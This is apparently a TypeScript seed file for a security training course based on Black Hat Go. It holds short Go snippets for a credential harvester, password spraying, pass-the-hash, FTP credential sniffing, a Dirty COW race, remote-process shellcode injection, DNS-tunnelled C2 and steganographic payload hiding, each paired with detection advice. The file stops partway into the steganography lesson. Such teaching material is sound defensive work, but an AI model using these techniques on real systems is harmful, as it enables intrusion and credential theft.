import type { Atom, Chapter, Lesson } from "../types";

/* ════════════════════════════════════════════════════════════════════
   SEED — Black Hat Go, Ch.1–14 (RangeForge Path B, PROJECT_PROMPT §13).
   Mirrors the Bash seed structure exactly: chapters → lessons (four beats)
   → atoms. Every offensive atom carries a mandatory mitigation note that
   seeds the Path G (Blue Team) Defend mirror (§5.1, §4.7). All targets are
   the synthetic lab (172.16.10.0/24, 10.1.0.0/24, DVGA, WarFTPD,
   Metasploitable 2, BadStore). Post-exploitation / persistence / evasion /
   exfil / RAT / driver content sets ethics:true; weaponization modules
   (B9/B12/B14) set tierUnlock:true.
   ════════════════════════════════════════════════════════════════════ */

export const goChapters: Chapter[] = [
  { id: "bh-go-c1", bookSlug: "black-hat-go", number: 1, order: 1, title: "Go Fundamentals", summary: "GOROOT/GOPATH, slices/maps, interfaces, goroutines/channels, JSON/XML tags, cross-compile, stripped builds.", lessonIds: ["B1"] },
  { id: "bh-go-c2", bookSlug: "black-hat-go", number: 2, order: 2, title: "TCP Scanners & Proxies", summary: "net.Dial/Listen, worker pools with WaitGroup, buffered channels, io.Copy, TCP proxy, netcat-style exec.", lessonIds: ["B2"] },
  { id: "bh-go-c3", bookSlug: "black-hat-go", number: 3, order: 3, title: "HTTP Clients", summary: "http.NewRequest/client.Do, JSON parsing, Shodan API, Metasploit MSGRPC, goquery scraping, document metadata.", lessonIds: ["B3"] },
  { id: "bh-go-c4", bookSlug: "black-hat-go", number: 4, order: 4, title: "HTTP Servers & Middleware", summary: "gorilla/mux, negroni, html/template, credential harvester, WebSocket keylogger, httputil C2 multiplexer.", lessonIds: ["B4"] },
  { id: "bh-go-c5", bookSlug: "black-hat-go", number: 5, order: 5, title: "DNS", summary: "miekg/dns, concurrent subdomain brute force, custom DNS server, DNS-tunneling C2.", lessonIds: ["B5"] },
  { id: "bh-go-c6", bookSlug: "black-hat-go", number: 6, order: 6, title: "SMB & NTLM", summary: "SMB dialects, NTLMSSP, BinaryMarshallable, NTOWFv2, password spray, pass-the-hash, NTLMv2 cracking.", lessonIds: ["B6"] },
  { id: "bh-go-c7", bookSlug: "black-hat-go", number: 7, order: 7, title: "Database & Filesystem Pillaging", summary: "mgo/BSON, database/sql, information_schema mining, regex column match, filepath.Walk secret hunting.", lessonIds: ["B7"] },
  { id: "bh-go-c8", bookSlug: "black-hat-go", number: 8, order: 8, title: "Raw Packet Processing", summary: "gopacket/pcap, BPF filters, layer decode, cleartext FTP credential sniffing, SYN scanning.", lessonIds: ["B8"] },
  { id: "bh-go-c9", bookSlug: "black-hat-go", number: 9, order: 9, title: "Writing & Porting Exploits", summary: "FTP overflow fuzzer, SQLi fuzzer, port JBoss deserialization and Dirty COW, syscall, msfvenom shellcode.", lessonIds: ["B9"] },
  { id: "bh-go-c10", bookSlug: "black-hat-go", number: 10, order: 10, title: "Go Plugins & Extendable Tools", summary: "buildmode=plugin, plugin.Open/Lookup, gopher-lua scripting, Tomcat credential guessing.", lessonIds: ["B10"] },
  { id: "bh-go-c11", bookSlug: "black-hat-go", number: 11, order: 11, title: "Cryptography: Implementation & Attacks", summary: "Hash cracking, bcrypt, constant-time HMAC, AES-CBC, RSA OAEP/PSS, mutual TLS, RC2 40-bit brute + Luhn.", lessonIds: ["B11"] },
  { id: "bh-go-c12", bookSlug: "black-hat-go", number: 12, order: 12, title: "Windows System Interaction", summary: "NewLazyDLL, OpenProcess/VirtualAllocEx/WriteProcessMemory, CreateRemoteThread, PE parsing, CGO, sRDI.", lessonIds: ["B12"] },
  { id: "bh-go-c13", bookSlug: "black-hat-go", number: 13, order: 13, title: "Steganography", summary: "PNG chunk structure, CRC-32, ancillary-chunk injection, XOR obfuscation, imgInject.", lessonIds: ["B13"] },
  { id: "bh-go-c14", bookSlug: "black-hat-go", number: 14, order: 14, title: "Building a Command-and-Control RAT", summary: "protobuf .proto, protoc, Implant/Admin gRPC services, channel brokering, polling implant, os/exec.", lessonIds: ["B14"] },
];

export const goLessons: Lesson[] = [
  {
    id: "B1",
    chapterId: "bh-go-c1",
    moduleCode: "B1",
    order: 1,
    title: "Go Fundamentals",
    summary: "The language substrate: types, concurrency, struct tags, and the cross-compile + strip flags every later implant ships with.",
    atomIds: ["b1-goroutine", "b1-jsontag", "b1-crosscompile", "b1-strip"],
    beats: {
      concept: {
        heading: "Why offensive tooling is written in Go",
        body: "Go cross-compiles to a single static binary for any <span class=\"mono\">GOOS/GOARCH</span> with no runtime to install on the target, and goroutines plus channels make massively concurrent scanners trivial. Struct field tags drive <span class=\"mono\">encoding/json</span> and <span class=\"mono\">encoding/xml</span> marshalling, which you'll lean on for every API client and C2 message.",
      },
      manualDo: {
        heading: "Hello Gophers, then a JSON round-trip",
        body: "Define a tagged struct and marshal it so you see exactly how field tags map Go names to wire names. This is the demo every later API client is built on.",
        block: { lang: "go", label: "json-demo.go", code: "type Host struct {\n  IP   string `json:\"ip\"`\n  Open []int  `json:\"open_ports\"`\n}\nb, _ := json.Marshal(Host{IP: \"172.16.10.11\", Open: []int{21, 80}})\nfmt.Println(string(b))" },
      },
      automate: {
        heading: "Cross-compile a stripped Linux binary",
        body: "Build for the lab target's OS/arch and strip symbols + DWARF with <span class=\"mono\">-ldflags</span> so the dropped binary is smaller and harder to reverse.",
        block: { lang: "bash", label: "build.sh", code: "GOOS=linux GOARCH=amd64 go build -ldflags \"-w -s\" -o agent ." },
      },
      defend: {
        heading: "Detecting stripped Go droppers",
        body: "Stripped Go binaries still carry recognizable runtime strings, the <span class=\"mono\">.gopclntab</span> section, and a distinctive function-name table that YARA and EDR fingerprint. Defenders alert on unsigned static ELF/PE binaries appearing in writable temp paths.",
        callout: { kind: "defense", text: "YARA on Go runtime artifacts (.gopclntab, buildid) and a flag on unsigned static binaries in /tmp catches stripped Go droppers despite -w -s." },
      },
    },
  },
  {
    id: "B2",
    chapterId: "bh-go-c2",
    moduleCode: "B2",
    order: 1,
    title: "TCP Scanners & Proxies",
    summary: "net.Dial/Listen, a worker-pool port scanner with WaitGroup and buffered channels, io.Copy plumbing for an echo server and TCP proxy.",
    atomIds: ["b2-netdial", "b2-workerpool", "b2-iocopy-proxy", "b2-nc-exec"],
    beats: {
      concept: {
        heading: "net is the whole networking surface",
        body: "<span class=\"mono\">net.Dial</span> opens a connection and <span class=\"mono\">net.Listen</span> accepts them; a <span class=\"mono\">net.Conn</span> is just an <span class=\"mono\">io.Reader</span> and <span class=\"mono\">io.Writer</span>. That single abstraction lets you build a scanner, an echo server, and a proxy from the same primitives plus goroutines.",
      },
      manualDo: {
        heading: "Dial one port, then a worker pool",
        body: "A successful <span class=\"mono\">net.Dial</span> means the port is open. Fan thousands of dials across a buffered worker pool, gated by a <span class=\"mono\">sync.WaitGroup</span>, to scan the range fast.",
        block: { lang: "go", label: "scanner.go", code: "for i := 0; i < workers; i++ {\n  go func() {\n    for p := range ports {\n      c, err := net.Dial(\"tcp\", fmt.Sprintf(\"172.16.10.11:%d\", p))\n      if err == nil { c.Close(); results <- p }\n    }\n    wg.Done()\n  }()\n}" },
      },
      automate: {
        heading: "io.Copy builds a TCP proxy",
        body: "Wire the client and upstream connections together with two <span class=\"mono\">io.Copy</span> goroutines and you have a transparent TCP proxy — the basis for interception and a netcat-style relay.",
        block: { lang: "go", code: "go io.Copy(upstream, client)\nio.Copy(client, upstream)" },
      },
      defend: {
        heading: "Spotting the scan and the relay",
        body: "A worker-pool scan produces a fan of short-lived SYN/RST connections from one source — the classic port-sweep signature. A TCP proxy shows up as a single host bridging two flows with mirrored byte counts.",
        callout: { kind: "defense", text: "Rate-limit and alert on N distinct dst ports from one src in a short window; netflow that pairs symmetric inbound/outbound byte counts exposes a relay." },
      },
    },
  },
  {
    id: "B3",
    chapterId: "bh-go-c3",
    moduleCode: "B3",
    order: 1,
    title: "HTTP Clients",
    summary: "http.NewRequest/client.Do, JSON decoding, a Shodan API client, Metasploit MSGRPC, goquery scraping, and document-metadata harvesting.",
    atomIds: ["b3-newrequest", "b3-shodan", "b3-msgrpc", "b3-goquery"],
    beats: {
      concept: {
        heading: "Build the request, then Do it",
        body: "<span class=\"mono\">http.NewRequest</span> lets you set method, headers, and body before an <span class=\"mono\">http.Client.Do</span> sends it, so you control auth and content-type precisely. Decode the response with <span class=\"mono\">json.NewDecoder(resp.Body).Decode(&v)</span> into the tagged structs from B1.",
      },
      manualDo: {
        heading: "Query the Shodan API",
        body: "Construct a request to the host-lookup endpoint, send it, and decode the JSON into a typed struct. In the lab this hits a mock Shodan endpoint so no real external host is contacted.",
        block: { lang: "go", label: "shodan.go", code: "req, _ := http.NewRequest(\"GET\", api+\"/shodan/host/\"+ip+\"?key=\"+key, nil)\nresp, _ := client.Do(req)\ndefer resp.Body.Close()\njson.NewDecoder(resp.Body).Decode(&host)" },
      },
      automate: {
        heading: "Scrape metadata with goquery",
        body: "Drive the Metasploit MSGRPC interface or scrape DVGA's pages with <span class=\"mono\">goquery</span>, then pull author/creator fields out of harvested docx/xlsx files to build a username list.",
        block: { lang: "go", code: "doc, _ := goquery.NewDocumentFromReader(resp.Body)\ndoc.Find(\"a[href]\").Each(func(_ int, s *goquery.Selection) {\n  href, _ := s.Attr(\"href\"); fmt.Println(href)\n})" },
      },
      defend: {
        heading: "Detecting API abuse and scraping",
        body: "Automated clients betray themselves with a fixed Go <span class=\"mono\">User-Agent</span> (<span class=\"mono\">Go-http-client/1.1</span>), high request rates, and no JS/asset fetches. Strip metadata from published documents so harvesters find no author names to spray.",
        callout: { kind: "defense", text: "Alert on default Go-http-client User-Agent + high request rate; scrub document metadata (exiftool) before publishing to deny username harvesting." },
      },
    },
  },
  {
    id: "B4",
    chapterId: "bh-go-c4",
    moduleCode: "B4",
    order: 1,
    title: "HTTP Servers & Middleware",
    summary: "gorilla/mux routing, negroni middleware, html/template — built into a credential harvester, a WebSocket keylogger, and an httputil-based C2 multiplexer.",
    atomIds: ["b4-mux", "b4-harvester", "b4-ws-keylogger", "b4-c2-mux"],
    beats: {
      concept: {
        heading: "Routers, middleware, and templates",
        body: "<span class=\"mono\">gorilla/mux</span> maps URL patterns to handlers and <span class=\"mono\">negroni</span> chains middleware (logging, recovery, your own logic) around them. <span class=\"mono\">html/template</span> renders pages server-side — the same machinery that clones a login portal for a credential harvester.",
      },
      manualDo: {
        heading: "Stand up a cloned-login harvester",
        body: "Serve a template that mimics the DVGA login page, log the posted credentials, then redirect the victim to the real site so nothing looks amiss.",
        block: { lang: "go", label: "harvester.go", code: "r := mux.NewRouter()\nr.HandleFunc(\"/login\", func(w http.ResponseWriter, req *http.Request) {\n  req.ParseForm()\n  log.Printf(\"creds u=%s p=%s\", req.FormValue(\"user\"), req.FormValue(\"pass\"))\n  http.Redirect(w, req, \"http://172.16.10.11/\", http.StatusFound)\n}).Methods(\"POST\")" },
      },
      automate: {
        heading: "WebSocket keylogger + C2 multiplexer",
        body: "Upgrade a connection to WebSocket to stream injected keystrokes back, and use <span class=\"mono\">httputil.ReverseProxy</span> to multiplex many implant sessions through one front-end host.",
        block: { lang: "go", code: "proxy := &httputil.ReverseProxy{Director: func(r *http.Request) {\n  r.URL.Scheme = \"http\"\n  r.URL.Host = implantFor(r.Header.Get(\"X-Session\"))\n}}\nhttp.Handle(\"/c2/\", proxy)" },
      },
      defend: {
        heading: "Catching harvesters and covert channels",
        body: "A credential harvester lives on a look-alike domain with a fresh certificate and a POST handler that redirects off-site — anomalies a proxy and DNS-monitoring catch. A keylogger's WebSocket and a C2 multiplexer's uniform session headers stand out against normal traffic.",
        callout: { kind: "defense", text: "Flag newly-registered look-alike domains and off-site login redirects; inspect long-lived WebSockets and constant per-request session headers as covert-channel indicators." },
      },
    },
  },
  {
    id: "B5",
    chapterId: "bh-go-c5",
    moduleCode: "B5",
    order: 1,
    title: "DNS",
    summary: "miekg/dns to brute subdomains concurrently, write a custom authoritative DNS server, and tunnel C2 traffic over DNS.",
    atomIds: ["b5-dns-query", "b5-subbrute", "b5-dns-server", "b5-dns-tunnel"],
    beats: {
      concept: {
        heading: "DNS as a query API and a covert channel",
        body: "The <span class=\"mono\">miekg/dns</span> library builds and sends arbitrary records, so resolving a wordlist of names against the lab resolver enumerates subdomains. Because DNS is allowed almost everywhere, the same library lets you stand up a server that encodes C2 data into queries and responses.",
      },
      manualDo: {
        heading: "Concurrent subdomain brute force",
        body: "Send an A query per candidate name from a goroutine pool against the lab's resolver and keep the names that resolve into the corporate <span class=\"mono\">10.1.0.0/24</span> space.",
        block: { lang: "go", label: "subbrute.go", code: "m := new(dns.Msg)\nm.SetQuestion(dns.Fqdn(sub+\".acme.lab\"), dns.TypeA)\nin, _, err := c.Exchange(m, \"10.1.0.2:53\")\nif err == nil && len(in.Answer) > 0 { found <- sub }" },
      },
      automate: {
        heading: "DNS server that brokers tunnelled C2",
        body: "Register a handler with <span class=\"mono\">dns.HandleFunc</span> for your controlled zone; decode the implant's data out of the queried label and answer with a TXT record carrying the next task.",
        block: { lang: "go", code: "dns.HandleFunc(\"c2.acme.lab.\", func(w dns.ResponseWriter, r *dns.Msg) {\n  data := decodeLabel(r.Question[0].Name)\n  reply(w, r, nextTask(data))\n})" },
      },
      defend: {
        heading: "Detecting brute force and tunnelling",
        body: "Subdomain brute force produces a burst of NXDOMAIN responses from one resolver client. DNS tunnelling shows abnormally long labels, high TXT/NULL query volume, and high entropy in subdomain names.",
        callout: { kind: "defense", text: "Alert on NXDOMAIN bursts per client and on long high-entropy labels / excessive TXT queries to one zone — the hallmark of subdomain brute force and DNS-tunnelled C2." },
      },
    },
  },
  {
    id: "B6",
    chapterId: "bh-go-c6",
    moduleCode: "B6",
    order: 1,
    title: "SMB & NTLM",
    summary: "Implement SMB dialects and NTLMSSP via BinaryMarshallable, compute NTOWFv2, then password-spray, pass-the-hash, and crack NTLMv2.",
    atomIds: ["b6-ntowfv2", "b6-spray", "b6-pth", "b6-ntlmv2-crack"],
    beats: {
      concept: {
        heading: "NTLM is a hash you can compute and replay",
        body: "SMB negotiates a dialect then authenticates with NTLMSSP; the <span class=\"mono\">BinaryMarshallable</span> interface lets you serialize each message exactly. <span class=\"mono\">NTOWFv2</span> is the keyed MD5 of the user's NT hash over username+domain — possessing it is enough to authenticate, which is what makes pass-the-hash work.",
      },
      manualDo: {
        heading: "Password-spray over SMB",
        body: "Try one password across many lab accounts (kpeterson, mrogers, jtorres) to avoid lockout, authenticating against the Metasploitable 2 SMB service.",
        block: { lang: "go", label: "spray.go", code: "for _, user := range users {\n  if ok := smbAuth(\"172.16.10.12\", user, password); ok {\n    fmt.Printf(\"[+] %s:%s\\n\", user, password)\n  }\n}" },
      },
      automate: {
        heading: "Pass-the-hash with NTOWFv2",
        body: "Feed a captured NT hash straight into the NTLMv2 response computation — no plaintext needed — to authenticate, then offline-crack NTLMv2 captures against a wordlist.",
        block: { lang: "go", code: "ntowf := ntowfV2(ntHash, user, domain)\nresp := computeNTLMv2Response(ntowf, serverChallenge, blob)\nauthenticate(conn, resp)" },
      },
      defend: {
        heading: "Detecting spray and hash replay",
        body: "Password spray generates many failed logons (event 4625) across accounts from one source. Pass-the-hash shows NTLM authentications with no preceding interactive Kerberos logon; disabling NTLM and enforcing SMB signing blunts both.",
        callout: { kind: "defense", text: "Correlate 4625 failures across many accounts from one host for spray; flag NTLM logons without Kerberos and enforce SMB signing + NTLM restriction to stop pass-the-hash." },
      },
    },
  },
  {
    id: "B7",
    chapterId: "bh-go-c7",
    moduleCode: "B7",
    order: 1,
    title: "Database & Filesystem Pillaging",
    summary: "mgo/BSON and database/sql to mine information_schema, regex-match interesting columns, and filepath.Walk the disk for secrets.",
    atomIds: ["b7-infoschema", "b7-colregex", "b7-filewalk"],
    beats: {
      concept: {
        heading: "Schemas and filesystems are loot maps",
        body: "<span class=\"mono\">database/sql</span> with a driver (and <span class=\"mono\">mgo</span> for MongoDB/BSON) lets you query <span class=\"mono\">information_schema</span> to learn every table and column without knowing the app. <span class=\"mono\">filepath.Walk</span> does the same for disk — recurse once, regex-match names, and surface secrets.",
      },
      manualDo: {
        heading: "Mine information_schema",
        body: "Enumerate column names from the BadStore database, then keep the ones whose names match a sensitivity regex (password, ssn, card, secret).",
        block: { lang: "go", label: "dbminer.go", code: "rows, _ := db.Query(\"SELECT table_name, column_name FROM information_schema.columns\")\nfor rows.Next() {\n  rows.Scan(&t, &c)\n  if re.MatchString(c) { fmt.Printf(\"%s.%s\\n\", t, c) }\n}" },
      },
      automate: {
        heading: "Walk the filesystem for secrets",
        body: "Recurse from a mount point with <span class=\"mono\">filepath.Walk</span> and flag files whose names or contents match credential patterns (.env, id_rsa, *.kdbx).",
        block: { lang: "go", code: "filepath.Walk(\"/\", func(p string, fi os.FileInfo, err error) error {\n  if err == nil && secretRe.MatchString(fi.Name()) { found = append(found, p) }\n  return nil\n})" },
      },
      defend: {
        heading: "Catching mass enumeration",
        body: "A pillaging client issues an unusual information_schema query and then reads many tables in sequence — a pattern DB audit logs surface. A filesystem walk touches a huge fan of files in a short window, which file-access auditing and EDR flag.",
        callout: { kind: "defense", text: "Audit information_schema queries and bulk table reads from one session; alert on processes that stat/open thousands of files (filepath.Walk) outside backup windows." },
      },
    },
  },
  {
    id: "B8",
    chapterId: "bh-go-c8",
    moduleCode: "B8",
    order: 1,
    title: "Raw Packet Processing",
    summary: "gopacket/pcap with BPF filters and layer decoding to sniff cleartext FTP credentials and craft a SYN scanner.",
    atomIds: ["b8-pcap-open", "b8-bpf", "b8-ftp-sniff", "b8-syn-scan"],
    beats: {
      concept: {
        heading: "Capture, filter, decode",
        body: "<span class=\"mono\">gopacket/pcap</span> opens a live interface; a <span class=\"mono\">BPF</span> filter narrows capture in-kernel before user space sees it. <span class=\"mono\">gopacket</span> then decodes each packet layer by layer so you can read TCP payloads — including cleartext credentials that protocols like FTP send in the open.",
      },
      manualDo: {
        heading: "Sniff cleartext FTP credentials",
        body: "Open the interface, set a BPF filter for port 21, and pull <span class=\"mono\">USER</span>/<span class=\"mono\">PASS</span> lines out of the TCP payload as they cross the wire to the lab FTP server.",
        block: { lang: "go", label: "ftpsniff.go", code: "handle, _ := pcap.OpenLive(\"eth0\", 1600, true, pcap.BlockForever)\nhandle.SetBPFFilter(\"tcp port 21\")\nfor pkt := range gopacket.NewPacketSource(handle, handle.LinkType()).Packets() {\n  if app := pkt.ApplicationLayer(); app != nil {\n    s := string(app.Payload())\n    if strings.HasPrefix(s, \"USER\") || strings.HasPrefix(s, \"PASS\") { fmt.Print(s) }\n  }\n}" },
      },
      automate: {
        heading: "Craft a SYN scanner",
        body: "Build and send raw SYN packets with gopacket's serialization, then watch for SYN-ACK replies to learn open ports without completing the handshake.",
        block: { lang: "go", code: "tcp := layers.TCP{SrcPort: 54321, DstPort: layers.TCPPort(p), SYN: true}\ntcp.SetNetworkLayerForChecksum(&ip)\ngopacket.SerializeLayers(buf, opts, &eth, &ip, &tcp)\nhandle.WritePacketData(buf.Bytes())" },
      },
      defend: {
        heading: "Defeating sniffers and SYN scans",
        body: "Cleartext capture is defeated by encrypting the protocol (FTPS/SFTP) so payloads carry no readable credentials. A half-open SYN scan leaves a fan of SYNs with no completed handshakes — a signature IDS and switch port-security flag.",
        callout: { kind: "defense", text: "Replace cleartext FTP with FTPS/SFTP so sniffed payloads are useless; detect SYN scans via many SYNs with no ACK completion from one source and enable switch port security/802.1X." },
      },
    },
  },
  {
    id: "B9",
    chapterId: "bh-go-c9",
    moduleCode: "B9",
    order: 1,
    title: "Writing & Porting Exploits",
    summary: "An FTP buffer-overflow fuzzer and SQLi fuzzer, then port JBoss deserialization (Python→Go) and Dirty COW (C→Go) using syscall and msfvenom shellcode.",
    atomIds: ["b9-ftp-fuzz", "b9-jboss-port", "b9-dirtycow-port", "b9-shellcode"],
    beats: {
      concept: {
        heading: "Porting is a translation discipline",
        body: "Fuzzing sends growing inputs until a service like WarFTPD crashes, pinpointing an overflow. Porting an exploit means translating its primitives — Python's request loop, C's <span class=\"mono\">syscall</span>s and race conditions — into Go's <span class=\"mono\">syscall.Syscall6</span> and goroutines while preserving exact behaviour.",
      },
      manualDo: {
        heading: "Fuzz WarFTPD until it overflows",
        body: "Send increasingly long USER strings to the lab WarFTPD service and detect the offset at which the connection dies — the crash that reveals the buffer overflow.",
        block: { lang: "go", label: "ftpfuzz.go", code: "for n := 100; n < 3000; n += 100 {\n  c, err := net.Dial(\"tcp\", \"172.16.10.13:21\")\n  if err != nil { fmt.Printf(\"[!] crashed at %d bytes\\n\", n); break }\n  fmt.Fprintf(c, \"USER %s\\r\\n\", strings.Repeat(\"A\", n))\n  c.Close()\n}" },
      },
      automate: {
        heading: "Port Dirty COW with Syscall6",
        body: "Translate the C race condition into Go: two goroutines, one calling <span class=\"mono\">madvise</span> and one writing to <span class=\"mono\">/proc/self/mem</span> via <span class=\"mono\">syscall.Syscall6</span>, plus msfvenom-generated shellcode for the JBoss deserialization port.",
        block: { lang: "go", code: "go func() { for { syscall.Syscall(syscall.SYS_MADVISE, mapAddr, n, MADV_DONTNEED) } }()\ngo func() { for { syscall.Syscall6(syscall.SYS_PWRITE64, fd, buf, n, off, 0, 0) } }()" },
      },
      defend: {
        heading: "Stopping overflows and the COW race",
        body: "Modern mitigations (ASLR, DEP/NX, stack canaries) break the WarFTPD overflow path, and the Dirty COW race (CVE-2016-5195) is closed by a kernel patch. EDR flags msfvenom shellcode signatures and anomalous <span class=\"mono\">/proc/self/mem</span> writes.",
        callout: { kind: "defense", text: "Patch the kernel to close Dirty COW; rely on ASLR/DEP/canaries against overflows; EDR signatures on msfvenom stagers and writes to /proc/self/mem catch the ports in-flight." },
      },
    },
  },
  {
    id: "B10",
    chapterId: "bh-go-c10",
    moduleCode: "B10",
    order: 1,
    title: "Go Plugins & Extendable Tools",
    summary: "buildmode=plugin with plugin.Open/Lookup and gopher-lua scripting to make a pluggable scanner that guesses Tomcat credentials.",
    atomIds: ["b10-buildplugin", "b10-lookup", "b10-lua", "b10-tomcat"],
    beats: {
      concept: {
        heading: "Extendability without recompiling the core",
        body: "Go's <span class=\"mono\">-buildmode=plugin</span> compiles a package to a <span class=\"mono\">.so</span> that the host loads at runtime with <span class=\"mono\">plugin.Open</span> and resolves symbols from with <span class=\"mono\">plugin.Lookup</span>. Embedding <span class=\"mono\">gopher-lua</span> goes further, letting operators drop in checks as scripts the binary never had to ship.",
      },
      manualDo: {
        heading: "Load a scanner check as a plugin",
        body: "Build a credential-guessing check as a plugin, then load it and resolve its exported function so the core scanner can call it against the lab Tomcat manager.",
        block: { lang: "go", label: "loader.go", code: "p, _ := plugin.Open(\"checks/tomcat.so\")\nsym, _ := p.Lookup(\"Check\")\ncheck := sym.(func(target string) bool)\ncheck(\"172.16.10.11:8080\")" },
      },
      automate: {
        heading: "Script Tomcat guessing in Lua",
        body: "Expose the HTTP primitive to a <span class=\"mono\">gopher-lua</span> state so the manager-login brute force is editable as a script, iterating the default Tomcat credential pairs.",
        block: { lang: "lua", label: "tomcat.lua", code: "for _, pair in ipairs(creds) do\n  if http_get(\"http://172.16.10.11:8080/manager/html\", pair.user, pair.pass) == 200 then\n    print(\"[+] \"..pair.user..\":\"..pair.pass)\n  end\nend" },
      },
      defend: {
        heading: "Detecting plugin-driven brute force",
        body: "Tomcat manager brute force is many 401s then a 200 against <span class=\"mono\">/manager/html</span> from one source. Restrict the manager app to localhost, change default credentials, and lock accounts after repeated failures.",
        callout: { kind: "defense", text: "Bind Tomcat /manager to localhost + remove default creds; alert on repeated 401s to /manager/html from one source as a credential-guessing signature." },
      },
    },
  },
  {
    id: "B11",
    chapterId: "bh-go-c11",
    moduleCode: "B11",
    order: 1,
    title: "Cryptography: Implementation & Attacks",
    summary: "Crack MD5/SHA256, use bcrypt and constant-time HMAC, implement AES-CBC and RSA OAEP/PSS with mutual TLS, and brute 40-bit RC2 validated by Luhn.",
    atomIds: ["b11-hashcrack", "b11-hmac-ct", "b11-aescbc", "b11-rc2-brute"],
    beats: {
      concept: {
        heading: "Use crypto right, then break weak crypto",
        body: "Fast hashes (MD5/SHA256) are crackable by wordlist, which is why passwords belong in <span class=\"mono\">bcrypt</span>; HMAC comparisons must use <span class=\"mono\">hmac.Equal</span> to avoid timing leaks. The flip side is attacking weak schemes — like brute-forcing a 40-bit RC2 key and validating each guess with the Luhn checksum.",
      },
      manualDo: {
        heading: "Crack a fast hash by wordlist",
        body: "Hash each candidate from a wordlist and compare against a captured digest to recover the plaintext — the reason MD5/SHA256 are unfit for password storage.",
        block: { lang: "go", label: "cracker.go", code: "for _, w := range words {\n  if fmt.Sprintf(\"%x\", sha256.Sum256([]byte(w))) == target {\n    fmt.Println(\"[+] cracked:\", w); break\n  }\n}" },
      },
      automate: {
        heading: "Brute 40-bit RC2, validate with Luhn",
        body: "Export-grade 40-bit RC2 has a small enough keyspace to brute; decrypt with each key and accept the result only when the recovered card number passes the Luhn check.",
        block: { lang: "go", code: "for key := uint64(0); key < (1 << 40); key++ {\n  pt := rc2Decrypt(ct, keyBytes(key))\n  if luhnValid(pt) { fmt.Printf(\"key=%x pt=%s\\n\", key, pt); break }\n}" },
      },
      defend: {
        heading: "Closing the crypto gaps",
        body: "Store passwords with a slow salted KDF (bcrypt/argon2) so wordlist cracking is infeasible, compare MACs in constant time, and retire export-grade ciphers like 40-bit RC2 entirely. Mutual TLS authenticates both ends so a stolen ciphertext alone yields nothing.",
        callout: { kind: "defense", text: "bcrypt/argon2 + per-user salt defeats fast-hash cracking; hmac.Equal stops timing oracles; disable RC2/export ciphers and require modern TLS with mutual auth." },
      },
    },
  },
  {
    id: "B12",
    chapterId: "bh-go-c12",
    moduleCode: "B12",
    order: 1,
    title: "Windows System Interaction",
    summary: "Call the Win32 API via NewLazyDLL, inject into a remote process with VirtualAllocEx/WriteProcessMemory/CreateRemoteThread, parse PE with debug/pe, and use CGO + sRDI.",
    atomIds: ["b12-lazydll", "b12-remoteinject", "b12-peparse", "b12-srdi"],
    beats: {
      concept: {
        heading: "Reaching the Win32 API from Go",
        body: "<span class=\"mono\">syscall.NewLazyDLL</span> resolves kernel32/ntdll exports on demand so you can call <span class=\"mono\">OpenProcess</span>, <span class=\"mono\">VirtualAllocEx</span>, <span class=\"mono\">WriteProcessMemory</span>, and <span class=\"mono\">CreateRemoteThread</span> directly. Those four calls are the classic remote-process injection chain; <span class=\"mono\">debug/pe</span> and sRDI let you map and run a reflective DLL in memory.",
      },
      manualDo: {
        heading: "Resolve a Win32 export",
        body: "Lazily load kernel32 and bind the procedures the injection chain needs so they can be invoked like ordinary Go functions in the lab Windows VM.",
        block: { lang: "go", label: "win.go", code: "kernel32 := syscall.NewLazyDLL(\"kernel32.dll\")\nopenProcess := kernel32.NewProc(\"OpenProcess\")\nvirtualAllocEx := kernel32.NewProc(\"VirtualAllocEx\")\nwriteProcessMemory := kernel32.NewProc(\"WriteProcessMemory\")\ncreateRemoteThread := kernel32.NewProc(\"CreateRemoteThread\")" },
      },
      automate: {
        heading: "Remote-process injection chain",
        body: "Open the target process, allocate RWX memory in it, write shellcode, and start a remote thread at that address — the canonical CreateRemoteThread injection, optionally via sRDI for a reflective DLL.",
        block: { lang: "go", code: "h, _, _ := openProcess.Call(PROCESS_ALL_ACCESS, 0, uintptr(pid))\naddr, _, _ := virtualAllocEx.Call(h, 0, uintptr(len(sc)), MEM_COMMIT, PAGE_EXECUTE_READWRITE)\nwriteProcessMemory.Call(h, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)), 0)\ncreateRemoteThread.Call(h, 0, 0, addr, 0, 0, 0)" },
      },
      defend: {
        heading: "Detecting remote injection",
        body: "The OpenProcess→VirtualAllocEx(RWX)→WriteProcessMemory→CreateRemoteThread sequence is a high-fidelity EDR signal, especially with RWX allocations and cross-process thread creation. Reflective/sRDI loads show executable memory with no backing file on disk.",
        callout: { kind: "defense", text: "EDR/ETW telemetry on cross-process VirtualAllocEx(RWX)+WriteProcessMemory+CreateRemoteThread is high-fidelity; flag executable memory regions with no file backing (reflective/sRDI loads)." },
      },
    },
  },
  {
    id: "B13",
    chapterId: "bh-go-c13",
    moduleCode: "B13",
    order: 1,
    title: "Steganography",
    summary: "Parse PNG chunk structure, recompute CRC-32, inject an ancillary chunk, and XOR-obfuscate the hidden payload — the imgInject tool.",
    atomIds: ["b13-pngchunks", "b13-crc32", "b13-inject", "b13-xor"],
    beats: {
      concept: {
        heading: "PNG is a chunk container with checksums",
        body: "A PNG is a signature followed by typed chunks, each prefixed by a length and suffixed by a <span class=\"mono\">CRC-32</span>. Lowercase first letters mark <span class=\"mono\">ancillary</span> chunks that viewers ignore — perfect cover. Injecting your own ancillary chunk hides data, provided you recompute the CRC so the file still parses.",
      },
      manualDo: {
        heading: "Read the chunk structure",
        body: "Walk a PNG chunk by chunk, reading each length, type, data, and CRC so you understand exactly where a new ancillary chunk can be spliced in before IEND.",
        block: { lang: "go", label: "imginject.go", code: "for {\n  var length uint32\n  binary.Read(r, binary.BigEndian, &length)\n  ctype := make([]byte, 4); io.ReadFull(r, ctype)\n  data := make([]byte, length); io.ReadFull(r, data)\n  var crc uint32; binary.Read(r, binary.BigEndian, &crc)\n  if string(ctype) == \"IEND\" { break }\n}" },
      },
      automate: {
        heading: "Inject an XOR-obfuscated chunk",
        body: "XOR the payload with a key, wrap it in an ancillary chunk, recompute the CRC-32 over type+data, and splice it before IEND so the image renders normally while carrying the hidden bytes.",
        block: { lang: "go", code: "obf := xorBytes(payload, key)\nctype := []byte(\"ruFr\")\ncrc := crc32.ChecksumIEEE(append(ctype, obf...))\nwriteChunk(out, ctype, obf, crc)" },
      },
      defend: {
        heading: "Detecting stego payloads",
